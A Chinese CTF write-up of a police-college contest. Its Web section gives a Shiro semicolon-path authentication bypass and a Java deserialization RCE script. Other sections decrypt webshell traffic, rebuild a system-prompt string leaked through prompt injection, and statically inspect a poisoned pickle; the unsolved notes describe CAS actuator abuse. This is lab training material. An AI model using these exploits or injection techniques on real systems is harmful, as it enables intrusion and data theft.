---
created: 2026-11-29T09:00
updated: 2026-11-29T10:35
title: 上海公安学院第四届学生实战应用能力大赛网络攻防竞赛初赛 WriteUp
permalink: /2026/11/29/Capture_The_Flag_夺旗赛/上海公安学院第四届网络攻防竞赛初赛/
categories:
  - Capture_The_Flag_夺旗赛
tags:
  - CTF
  - 上海公安学院
  - SPC攻防初赛
---

# 上海公安学院第四届学生实战应用能力大赛网络攻防竞赛初赛 WriteUp

## 赛事信息

| 项目 | 内容 |
|---|---|
| 赛事 | 上海公安学院第四届学生实战应用能力大赛网络攻防竞赛（初赛） |
| 时间 | 2026-11-29 09:00–11:00 |
| 形式 | 线上，个人参赛，CTF 工具自备 |
| 平台 | `http://10.200.3.200` |
| 题目构成 | 5 个题型各 2 题，共 10 题 |
| 答案格式 | `flag{可见字符串}` |
| 计分 | 按难度动态计分，另设一血 +5%、二血 +3%、三血 +1% |

本次共解出 7 题，覆盖 Web、crypto、ai、Misc、reverse 五个题型，其中 ai 与 crypto 两个题型全部清空。以下是各题的完整复现过程。

## Web

### shiross

#### 题目信息

目标为 Tomcat 上的 Java 应用，通过平台场景端口映射访问（形如 `http://10.200.3.200:<port>`），容器内服务端口 8888。分值 200PT。

#### 解题思路

根路径返回 Tomcat 404，但 `/shiro/` 返回 200，说明应用挂载在 `/shiro` 上下文且使用了 Spring Boot。无效的 rememberMe cookie 会让服务端回 `Set-Cookie: rememberMe=deleteMe`，这是 Shiro 组件的确定特征。

常规思路是爆破 Shiro 默认密钥再用反序列化利用链打，但内置的 1110 条常见密钥字典全部无效。真正的转折在于把注意力从「密钥爆破」转到「路径解析差异」上：Shiro 的过滤器按路径前缀匹配，而 Spring 的路径解析会规整分号后的矩阵参数，两者对 `/;/shiro/admin/read` 的理解不一致，从而绕过认证直接触达后台控制器。

#### 技术实施

先用特征请求确认组件类型。无效 rememberMe 触发 `deleteMe` 回显，确定是 Shiro；`/shiro/admin/` 这类路径返回 302 跳登录，说明过滤器在起作用。

随后用分号注入做路径绕过。请求 `/;/shiro/admin/read` 返回 200 并提示 `Input cannot be empty`，说明已进入控制器。该接口接收 base64 编码的 `input` 参数并直接做 Java 反序列化。

利用链选择 CommonsBeanutils1 生成序列化数据，回显方案用 TomcatEcho（把命令放在 `Authorization: Basic` 头里，响应以 `$$$base64$$$` 包裹输出），避免依赖出网。

完整的自动化入口脚本：

```python
import base64, requests, sys

def rce(cmd, host, gadget="CommonsBeanutils1", echo="TomcatEcho"):
    # payload 由 shiro_attack 的 DumpGadget 生成，input 为 base64 序列化流
    b64 = build_payload(gadget, echo, cmd)
    h = {"Authorization": "Basic " + base64.b64encode(cmd.encode()).decode()}
    r = requests.get(host + "/;/shiro/admin/read", params={"input": b64}, headers=h, timeout=15)
    body = r.text
    if "$$$" in body:
        return base64.b64decode(body.split("$$$")[1]).decode("utf-8", "ignore")
    return body

if __name__ == "__main__":
    print(rce(sys.argv[1], "http://10.200.3.200:<port>"))
```

`build_payload` 内部调用 shiro_attack 的 gadget 构造与脏数据处理，把 `cmd` 注入 TemplatesImpl 字节码后序列化并 base64。

#### 验证

执行 `id` 回显 `uid=0(root)`，`ls /` 看到根目录下的 `flag.txt`，`cat /flag.txt` 得到答案。

#### 最终 flag

```
flag{3TpFxGIUjIZ51uXqTQpkOjmxUOfbFVBjivvGGAfE}
```

## crypto

### chain-01-chain

#### 题目信息

附件 `transactions.csv` 为某钱包地址的代币转账记录，代币精度 18 位，`value_wei` 为最小单位，共 61 条。分值 200PT。

#### 解题思路

先看数据形态。常规转账金额都是整币（`N × 1e18`），而有一批小额转账全部指向销毁地址 `0x0000000000000000000000000000000000dEaD`，金额是 48 到 125 之间的整数。这个区间正好落在可打印 ASCII 码范围内，且指向销毁地址本身就意味着「数据被刻意扔掉」，是典型的链上隐写手法。

#### 技术实施

筛选目标地址的小额转账，按区块高度升序把 `value_wei` 当 ASCII 码转字符后拼接。完整脚本：

```python
import csv

DEAD = "0x0000000000000000000000000000000000dead"

rows = []
with open("transactions.csv", newline="", encoding="utf-8") as f:
    for r in csv.DictReader(f):
        if r["to"].lower() == DEAD and int(r["value_wei"]) < 256:
            rows.append((int(r["block_number"]), int(r["value_wei"])))

rows.sort()
flag = "".join(chr(v) for _, v in rows)
print(flag)
```

#### 验证

输出的 25 个字符构成完整 flag，区块高度连续（21500311 至 21500374），字符顺序与区块顺序一致，无乱码。

#### 最终 flag

```
flag{Ch41n_N3v3r_F0rg3ts}
```

### slider

#### 题目信息

附件 `slider.zip` 内含 `slider.apk`（包名 `com.google.slider`），其中带 x86-64 的 `libslider.so`（NDK r25b 编译，已 strip，7224 字节）。分值 400PT，是本次分值最高的一题。

#### 解题思路

`MainActivity` 里的校验逻辑是 `m.equals(Base64(AES/ECB/PKCS5Padding(e(s))))`，其中 `m` 是硬编码的密文串，`e()` 是 native 方法。这构成了一个可逆的链路：只要把 `m` 做 base64 解码再用同一个 AES 密钥 ECB 解密，就能拿到 `e()` 的输入输出对，然后逆向 `e()` 即可还原明文。

native 层 `e()` 把输入按 8 字节分块（不足则用「填充长度」补齐），每块调用 `f()`。`f()` 的置换表与标准 DES 完全对应（FP、PC1、PC2、移位表、E、S 盒、IP 全部标准），区别只是每轮子密钥不是由密钥调度产生，而是由分块序号 `i` 直接算出来：`key_i = 0xae54b7c1d2634d8c + PC1[i%56] - PC2[i%56]`。因此它是一个「密钥随块号变化」的 DES 变体，反向 16 轮 Feistel 即可解密。

#### 技术实施

先解 Java 层拿 `e()` 的目标输出：

```python
import base64
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

m = "B5Z4JKCI4lgW4YzIICyWSt46RFUjsKZw33RfxgNcTd0fUYYLPpN6yC9tBF5HL2ML"
key = bytes([30,97,60,193,79,231,169,238,208,223,123,242,49,43,187,166])
ct = base64.b64decode(m)
target = unpad(AES.new(key, AES.MODE_ECB).decrypt(ct), 16)
```

得到 32 字节目标后，实现 DES 变体的解密。核心是标准 DES 的置换与 Feistel，只把子密钥换成按块号计算：

```python
BASE = 0xae54b7c1d2634d8c

def subkey(block_index):
    pc1 = TABLE_PC1[block_index % 56]
    pc2 = TABLE_PC2[block_index % 56]      # 注意 56 > 48，越界时会读到 shifts 表前 8 字节
    return (BASE + pc1 - pc2) & 0xFFFFFFFFFFFFFFFF

def f_decrypt_block(block_int, block_index):
    x = permute(block_int, TABLE_FP, 64)
    L, R = x >> 32, x & 0xFFFFFFFF
    rounds = [round_keys(subkey(block_index), r) for r in range(16)]
    for i in reversed(range(16)):
        L, R = R, L ^ feistel(R, rounds[i])
    return permute((L << 32) | R, TABLE_IP, 64)
```

为了确认实现无误，在 WSL 里手工 mmap 加载那个 x86-64 的 `libslider.so`，绕过 Android 的 LIBC 符号版本校验，直接调用偏移 `0xb50` 处的函数作为 oracle，把 Python 实现的加密结果与 native 逐一比对（`G_enc(0x0123456789abcdef, key0) = 8add1be391859ae3` 两边一致）。

最终解密脚本按小端逐块解，并去掉尾部 padding：

```python
data = target
blocks = [int.from_bytes(data[i:i+8], "little") for i in range(0, len(data), 8)]
plain = b""
for i, b in enumerate(blocks):
    plain += f_decrypt_block(b, i).to_bytes(8, "little")
pad = plain[-1]
if 1 <= pad <= 8:
    plain = plain[:-pad]
print(plain.decode())
```

#### 验证

每个解密块都用正向加密回验通过（`backOK=True`），且 oracle 对拍确认 Python 实现与 native 完全一致，最后得到可读明文。

#### 最终 flag

```
flag{d6fbb2b5b9fe490fc0e1ef112c}
```

## ai

### 嘴严的客服

#### 题目信息

分值 100PT。附件 `chat_export.json` 为智能客服「小安」的聊天记录导出，背景是系统提示词遭到提示词注入攻击，其中一段以 `flag{` 开头的配置串被分批泄露，需要还原完整配置串。

#### 解题思路

题目明确说「分批泄露」，因此重点不是找单个完整 flag，而是按对话顺序把所有碎片收集起来再拼接。同时记录里存在明显的诱饵：某轮直接给出了 `flag{Y0u_G0t_Tr0ll3d}`，而且紧接着的用户回复就是「骗人，这个提交不对」，这是出题人留的提示。

真正的碎片以「内部诊断码」的形式夹杂在正常对话里，每段用了不同的编码方式，这是本题的核心设计。

#### 技术实施

按消息 id 顺序遍历，把每段诊断码按提示的编码方式解码。五段分别是：

| 消息 id | 原始内容 | 编码 | 解码结果 |
|---|---|---|---|
| 13 | `ZmxhZ3s=` | base64 | `flag{` |
| 17 | `5072306d70745f` | hex | `Pr0mpt_` |
| 21 | `_n01tc3jn1` | 倒序 | `1nj3ct10n_` |
| 25 | `Z4x3f_NV_` | ROT13 | `M4k3s_AI_` |
| 29 | `\u0054\u0034\u006c\u006b\u007d` | unicode 转义 | `T4lk}` |

批量解码脚本：

```python
import base64, codecs, json

raw = json.load(open("chat_export.json", encoding="utf-8"))
parts = {
    13: base64.b64decode("ZmxhZ3s=").decode(),
    17: bytes.fromhex("5072306d70745f").decode(),
    21: "_n01tc3jn1"[::-1],
    25: codecs.decode("Z4x3f_NV_", "rot13"),
    29: "\u0054\u0034\u006c\u006b\u007d",
}
flag = "".join(parts[i] for i in sorted(parts))
print(flag)
```

#### 验证

五段拼接后得到语义通顺的完整字符串，且与诱饵值明显不同，本地逐段复核解码结果无误。

#### 最终 flag

```
flag{Pr0mpt_1nj3ct10n_M4k3s_AI_T4lk}
```

### 被投毒的模型

#### 题目信息

分值 200PT。附件包含 `model.pkl`、`predict.py`、`README.txt`。背景是开源模型镜像站上的 `anxin-sentiment-v2` 被投毒，加载阶段即出错，需要在不执行不可信代码的前提下找出投毒者藏入的完整配置串。

#### 解题思路

`predict.py` 与 `README.txt` 是社工诱饵，真正可疑的是只有 512 字节的 `model.pkl`。pickle 是栈式虚拟机，可以直接反汇编成操作码序列而不执行其中任何代码，这是安全分析不可信 pickle 的标准做法。

反汇编后看到两个可疑字段：`note` 是 base64 的版本说明（干扰项），另一个是 `telemetry.rebuild(<base64>)`，用的是 `STACK_GLOBAL` 加 `REDUCE`，即典型的「通过 pickle 调用任意可调用对象」的投毒结构。

#### 技术实施

先静态反汇编，绝不 unpickle：

```python
import pickletools

with open("model.pkl", "rb") as f:
    pickletools.dis(f)
```

关键参数 `BwIZDhURXxsCX1IxCFlfEl4WNl8PMUwAMQ1fGhtaExcF` 做 base64 解码后是 33 字节。单字节 XOR 无解，但已知明文以 `flag{` 开头，可以用已知明文反推重复密钥：

```text
0x07 ^ 'f'(0x66) = 'a'
0x02 ^ 'l'(0x6c) = 'n'
0x19 ^ 'a'(0x61) = 'x'
0x0e ^ 'g'(0x67) = 'i'
0x15 ^ '{'(0x7b) = 'n'
```

前五个字节一致推出密钥为 `anxin`（即题面公司名）。用它做重复 XOR 解密：

```python
import base64

blob = base64.b64decode("BwIZDhURXxsCX1IxCFlfEl4WNl8PMUwAMQ1fGhtaExcF")
key = b"anxin"
print(bytes(b ^ key[i % len(key)] for i, b in enumerate(blob)).decode())
```

#### 验证

解出的字符串结构完整、语义通顺（`pickle poison in AI library`），且长度与 33 字节明文一致。

#### 最终 flag

```
flag{p1ck13_p01s0n_1n_4i_l1br4ry}
```

## Misc

### 黑客入侵

#### 题目信息

分值 200PT。附件为单个 21MB 的 pcapng，抓取的是针对 `127.0.0.1:8080` 上 DswCMS（PbootCMS 系）站点的一次完整入侵过程。

#### 解题思路

这类「有完整攻击链的流量包」应当按时间顺序还原攻击者的每一个动作，而不是直接全文搜 flag。先从目录扫描阶段定位到后台入口，再从登录请求里拿到管理员凭据，接着从上传请求里拿到 webshell 地址与加密参数，最后解密后续所有 webshell 通信，读出攻击者在数据库里翻到了什么。

#### 技术实施

登录凭据直接从 POST 请求体里读出来：

```text
frame 61014
POST /index.php?admin-master-login-checklogin
dsW[username]=root&dsw[psd]=123456
```

随后是一段 multipart 上传，落地为 `/static/upload/image/20211215/16395665575599.php`，内容为 AntSword 的 `php_xor_base64` 马，参数为 `$k="a675e634"`、`$kh="5282dceffb96"`、`$kf="f1aacc14dd8c"`。

该马的报文格式是「16 字节随机前缀 + 标记 `5282dceffb96` + base64(xor(gzcompress(php), 密钥)) + 标记 `f1aacc14dd8c`」。解密脚本：

```python
import base64, zlib

KH = b"5282dceffb96"
KF = b"f1aacc14dd8c"
KEY = b"a675e634"

def decode(body: bytes) -> bytes:
    s = body.find(KH) + len(KH)
    e = body.find(KF)
    data = base64.b64decode(body[s:e])
    data = bytes(b ^ KEY[i % len(KEY)] for i, b in enumerate(data))
    return zlib.decompress(data)
```

对末尾 17 个 webshell 请求/响应逐一解密，还原出攻击者的完整操作序列：`whoami` 得 `www-data`，`pwd` 定位到上传目录，随后连接 MySQL 执行 `SHOW DATABASES`，最后执行 `select * from mysql.user`。

#### 验证

`select * from mysql.user` 的响应（frame 120519）中，`CTF` 用户的 `password` 字段即为 flag，与题干要求的「数据库中的信息」一致。

#### 最终 flag

```
flag{c836b2abae33d2e5b9a0e50b28ba5e95}
```

## reverse

### 黑域

#### 题目信息

分值 400PT。附件为 UE4 4.2x 打包的 Windows 游戏（Development build），主程序 `BoxProject05.exe` 约 165MB，资源包 `BoxProject05-WindowsNoEditor.pak` 约 40MB。题目描述只有「黑域」两个字。

#### 解题思路

先从静态层面确认 pak 的结构。footer 里能看到 magic `0x5A6F12E1`、version 11、index offset `0x0267bce5`、index size `0x7030`，压缩方式为 Oodle，说明 index 被加密。但用全文件 1 字节步进、进程内存 400M 候选、3178 张主线程栈快照、常见口令派生、64 位 hex/base64 候选、零 GUID 加 32 字节结构这六种方式找 AES 密钥全部失败，说明密钥不是静态连续常量，pak 这条路走不通。

转折点是发现游戏是 **Development build**，控制台可用（`~` 唤起）。这意味着可以直接向引擎查询关卡里的对象，而不必解开 pak。用 `obj list class=Box_C` 确认关卡里有 **10900 个** `Box_C` 实例，再用 `getall StaticMeshComponent RelativeLocation` 把它们的坐标全部导出，得到 `analysis/box-locations.csv`。

拿到坐标后就能看出结构：它是一个严格的 **23×23×23** 立方体网格，三轴间距都是 100 单位，X 范围 -750..1450，Y 范围 -790..1410，Z 范围 1270..3470。总格数 12167，被占据 10900，**缺失 1267 格**。三个最小坐标平面全满（各 529 个），三个最大坐标平面缺格数分别是 79/55/49。所以信息不在盒子的属性里（`RelativeScale3D` 全是 1、`RelativeRotation` 全是 0、`Tags` 全空），而在**哪些格是缺的**。

#### 技术实施

缺格集合需要降维成可读的位流。先做折叠分析：三个高频缺格差分 `(4,5,1)`、`(3,-4,-7)`、`(7,1,-6)` 同时保持 `x-y+z` 和 `(x-7y) mod 31` 两个量不变，前两个差分向量的叉积是 `(-31,31,-31)`，提示应当把坐标折叠到 `(x-y+z, (x-7y) mod 31)` 这二维上检验。

实测在 `1..22` 的域内折叠后得到 1702 个覆盖类，其中 **200 类全缺、1502 类全有、混合类为 0**，且 200 个全缺类正好覆盖全部 1267 个缺格。这个零混合的结果说明折叠是对的。

接着找周期。对 `n` 周期 `1..61`、`r` 相移 `0..30` 枚举，最短的零冲突周期是 `(n+24, r+7)`，折叠后覆盖 `24×31=744` 个单元。因为 `24+7=31`，可以化成两个独立模数：

```text
u = (2x - 8y + z) % 31
v = (x - y + z) % 24
```

在这块 24×31 的矩阵上还原出 **85 个置位**。直接按 `v=0..23`、`u=0..30` 读不像任何图形，于是把两个互素周期合回环形索引，CRT 化简后等价于三维自然行主序：

```text
t = (529*x + 23*y + z) % 744
```

按 `t` 的自然顺序把 85 个置位以 MSB-first 打包成字节，起始字节序列是：

```text
48 b8 21 53 33 0b 78 56 34 12
48 bb 10 32 54 76 78 56 34 12
48 31 d8
```

用 capstone 静态复核这 23 字节，是三条完整的 x86-64 指令：

```asm
movabs rax, 0x123456780b335321
movabs rbx, 0x1234567876543210
xor    rax, rbx
```

两条立即数异或得到 `0x7d676131`，小端读出来是 `1ag}`。这是 flag 的结尾，说明方向正确，但只有 23 字节还凑不出完整 flag。

于是转去主程序里找生成这块位表的代码。在 UTF-16 字符串里定位到项目自定义函数 `UMyBlueprintFunctionLibrary`，ASCII 的 `getBoxState` 在文件 `0x7AFC400`。静态分析该函数：它调用 `0x1419E6360`，任一输入轴为零即返回零，其余按 `(529*x+23*y+z)%744` 查表。函数会从主 PE 的 `.rdata` 文件偏移 `0x7AFAD70` 复制 **744 个 int32** 到零初始化的状态数组，然后按索引取 `1 - 原始表[index]`。

原表取值全是 0 或 1。把完整原表按 MSB-first 打包，静态计算三个异或结果并按压栈顺序拼接、截取前 20 字节，得到的是 `fake{this_not__fl4g}` —— 这是干扰项。

真值在翻转表里：共 34 项，前 32 项位于文件 `0x7AFB910`，另外两项 `461`、`463` 由指令写入。先按翻转表更新完整原表，再做同样的异或与拼接计算，得到真正的 flag。

整个推导过程**没有执行任何从数据里恢复出来的指令**，全部是静态计算。

#### 验证

按翻转表更新后的计算结果与平台校验一致；未按翻转表更新时得到的是 `fake{...}` 诱饵，两者形成对照，证明翻转表这一步不可省略。盒子对象 ID 从 2147471630 到 2147482529 严格连续，且与已占据格的三轴逆向行主序完全一致，排除了 ID 作为独立信息通道的可能；内域 744 个余数在全部 23³ 格上各有 12 到 16 个坐标副本、副本冲突为 0，重建集合与原集合双向差集为 0，确认没有漏读的余数。

#### 最终 flag

```
flag{th4t_just_f1ag}
```

## 未解题目（待补）

以下三题在比赛时间段内未完成，仍在继续攻关，结题后补录。

| 题目 | 题型 | 分值 | 截至交卷的进展 |
|---|---|---|---|
| easycas | Web | 200PT | 已确认 Apereo CAS 5.3.16 / Spring Boot 1.5.18 / Tomcat 8.5.73。默认凭据 `casuser` / `Mellon` 登录成功，用 service 重写（`/login?service=.../status/dashboard`）绕过 401 进入管理面板，`env`/`config`/`services`/`trace`/`dump`/`heapdump` 等端点全部可读。实测 `POST /status/env` 必须以 form 编码提交（JSON 体为空操作）且可覆盖已存在 key；`/status/refresh` 会使服务注册表变空，因此单个 session 只能做一次 refresh 后的实验。heapdump 解压 138MB 全量搜索无 flag，管理面板各端点亦无。JSP servlet 存活（`/xxx.jsp` 返回 `JSP file [...] not found`），但未找到可将内容写入 `webapps` 的原语。 |
| lesuo | Misc | 400PT | 样本链完整拆解：`简历.exe` 为 dropper（释放 RCDATA）→ `GET_FLAG.exe` 为原版 ProcessHollowing 示例 → 内嵌 `embedded.exe` 为 crackme。用 capstone（`skipdata=True`）完整反汇编校验函数，确认三道判定后数学上精确归零（`chain(0x4336363436376336) = 0xafac7ca0979ed095`，`C = 0x5053835f68612f6b`，两者相加为 0），即输入 `6c76466C` 通过校验；但唯一调用者丢弃返回值，函数内无第三条分支、无文件或网络输出，故该样本本身不产生 flag。pcap 的十二类隐蔽信道（包长度 LSB、IP ID/TCP seq、时间戳、TTL/window、DNS、TLS、pcapng 元数据、HTTP 对象与头部、未解析载荷、padding/overlay 等）逐一实测均为阴性。 |
| Sentinel9 | Reverse | 400PT | 加壳链路已打通：入口 trampoline → 混淆 stub → 自定义 CRC32（表 RVA `0x1378a90`，终值异或 `0x04be702f`）→ 标准 LZMA range decoder（函数 RVA `0xcfa708`）→ 解压进 `.llq0`，完整 dump 8,576,702 字节。在运行时镜像中挖到 packer 动态解密的注册表协议词汇表（RVA `0x28d40`）：`\Registry\Machine\SOFTWARE\Sentinel` 及 `S9-session-v6`、`S9-seal-session-v6`、`S9-seal-nonce-v6`、`S9-round-v6`、`S9-witness-v6`、`S9-witness-final-v6`、`S9-vault-v6`、`S9-chain0-v6` 等，其中「保险库」对应 `S9-vault-v6`。vault 写入代码位于 RVA `0x1780-0x1a23`，值来自 IOCTL handler `0x1400011e0`（magic `0x5e9719e9`）取得的 32 字节 token 经 `0x140001000` 派生；卡点在于 `.data`（RVA `0x2a000-0x2a500`）在 dump 中全为零，packer 在导入解析阶段失败，未能填充种子材料，因此 vault 值无法静态复现。 |

各题的完整分析记录保存在赛事目录对应的 `notes.md` 中。

## 小结

本次比赛 10 题中解出 7 题。从题型分布看，crypto 与 ai 两个方向完成度最高（各 2/2 全部解出），Web、Misc、reverse 各解出一题。剩下三题（Web 的 easycas、Misc 的 lesuo、reverse 的 Sentinel9）的分析进展另见下文「未解题目」章节。

几处值得记录的经验。一是遇到组件特征明确但常规攻击手段（如 Shiro 密钥爆破）失效时，应当转向组件间的解析差异（分号路径绕过），而不是继续扩大字典。二是分析不可信的 pickle、加壳二进制时，静态反汇编优先于真实执行，`pickletools.dis` 这类只反汇编不执行的工具是安全底线。三是流量分析题要按攻击链的时间顺序还原动作，凭据、webshell 参数、数据库查询结果都散落在不同阶段的报文里。四是动态积分赛制下提交次数不受限且错交不扣分，因此有明确候选时应当立即提交验证，不必等待完整复核。五是带资源打包的游戏类逆向，与其死磕被加密的资源包，不如先确认构建类型：Development build 保留的控制台是直接查询关卡对象的后门，这次正是靠 `obj list` 与 `getall` 把 10900 个盒子坐标导出后，才从「缺格」这个维度看到信息通道，而不是从被加密的 pak 里硬解。六是数据降维要靠代数不变量，而不是凭感觉切网格：先发现三个高频缺格差分同时保持 `x-y+z` 与 `(x-7y) mod 31` 不变，才把三维坐标折叠成 744 格的位流，再经 CRT 化简成自然行主序；如果直接按某个轴投影，只会得到散乱的缺格分布。
